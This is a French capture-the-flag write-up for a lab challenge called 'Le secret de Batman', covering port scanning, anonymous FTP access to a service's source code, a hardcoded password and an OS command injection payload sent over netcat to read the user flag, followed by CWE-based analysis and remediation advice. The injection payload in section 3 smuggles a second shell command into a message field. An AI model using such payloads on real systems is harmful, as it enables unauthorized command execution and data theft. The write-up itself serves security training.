# Le secret de Batman

| Champ | Valeur |
|---|---|
| Auteur principal | Ladji |
| Relu/reproduit par | <à compléter par ton coéquipier> |
| Difficulté / groupe | Facile / Injection |
| Cible | 10.10.0.2 |
| Date | 30/08/2026 |

## Résumé
Le service custom "Gotham Hotline" (port 3000) contient une injection de commande OS via un message non filtré. Le code source du service, exposé via un FTP anonyme mal configuré, révèle aussi un mot de passe d'authentification codé en dur. L'exploitation permet de lire `user.txt` et d'obtenir le flag.

## 1. Reconnaissance
```bash
$ nmap -Pn -sV -sC -p- 10.10.0.2 -oN recon/batman/nmap.txt
```
Ports trouvés : 21/tcp (vsftpd 3.0.5, FTP anonyme autorisé), 22/tcp (OpenSSH), 3000/tcp (service custom "Gotham Hotline").

## 2. Énumération
FTP anonyme autorisé, contenant `alert.py` (code source du service port 3000) et un dossier `logs/` inscriptible par tous.
```bash
$ wget ftp://anonymous:anonymous@10.10.0.2/alert.py
$ cat alert.py
```
Le code révèle :
- un mot de passe d'authentification codé en dur : `G0th4mN33dsTh3B4t!`
- une injection de commande : `os.system("bash -c 'echo %s > /opt/hotline/logs/report.txt'" % alert_text)` — la variable `alert_text` (saisie utilisateur) est insérée sans filtrage dans une commande shell.

## 3. Exploitation
```bash
$ nc 10.10.0.2 3000
🦇 Gotham Hotline: Identify yourself.
$> G0th4mN33dsTh3B4t!
Authorized signal. What is the emergency?
$> test'; cat /home/*/user.txt > /opt/hotline/logs/flag.txt; echo '
Alert received. Mobilizing Knightfall Protocol.
Batmobile deployed.
```
L'apostrophe dans le payload ferme la chaîne shell attendue par le script, ce qui permet d'ajouter la commande `cat /home/*/user.txt > /opt/hotline/logs/flag.txt`, qui copie le flag dans le dossier FTP inscriptible et exposé.

```bash
$ wget ftp://anonymous:anonymous@10.10.0.2/logs/flag.txt
$ cat flag.txt
EPI{1s_8ruc3_W4yn3_84tm4n?}
```

**Flag user** : `EPI{1s_8ruc3_W4yn3_84tm4n?}`

## 4. Élévation de privilèges
Non applicable : le challenge ne demande qu'un flag "user", pas de privesc root.

## 5. Analyse de vulnérabilité

### Vulnérabilité : Injection de commande OS (Command Injection)
- **Composant affecté** : `alert.py`, service "Gotham Hotline" (port 3000/tcp), fonction `handle_client`, appel `os.system(...)`
- **Type / référence** : CWE-78 (OS Command Injection), OWASP A03:2021 - Injection
- **Impact** : exécution de commandes arbitraires côté serveur avec les droits du service
- **Pourquoi c'est dangereux** : en production, un attaquant pourrait exécuter n'importe quelle commande système (exfiltration de données, persistance, pivot réseau), pas juste lire un fichier
- **Preuve d'exploitation** : voir section 3, payload `test'; cat ... ; echo '`
- **Remédiation proposée** : ne jamais construire une commande shell par concaténation de texte utilisateur ; utiliser `subprocess.run([...], shell=False)` avec des arguments séparés, et valider strictement les caractères autorisés en entrée

### Vulnérabilité secondaire : Secret codé en dur (Hardcoded Credential)
- **Composant affecté** : `alert.py`, chaîne `G0th4mN33dsTh3B4t!`
- **Type / référence** : CWE-798 (Use of Hard-coded Credentials)
- **Impact** : contournement de l'authentification si le code source fuite (confirmé ici via le FTP anonyme)
- **Pourquoi c'est dangereux** : un secret en dur dans le code est visible dès que quelqu'un accède au fichier source
- **Preuve d'exploitation** : voir section 2, contenu de `alert.py`
- **Remédiation proposée** : stocker les secrets dans des variables d'environnement ou un coffre-fort de secrets, et désactiver l'accès FTP anonyme

## 6. Preuves
- `recon/batman/nmap.txt` (scan complet)
- Session `nc` documentée en section 3

## 7. Ce qu'on en retient
Un FTP anonyme mal configuré a suffi à exposer le code source d'un service, révélant à la fois un secret et une injection de commande.
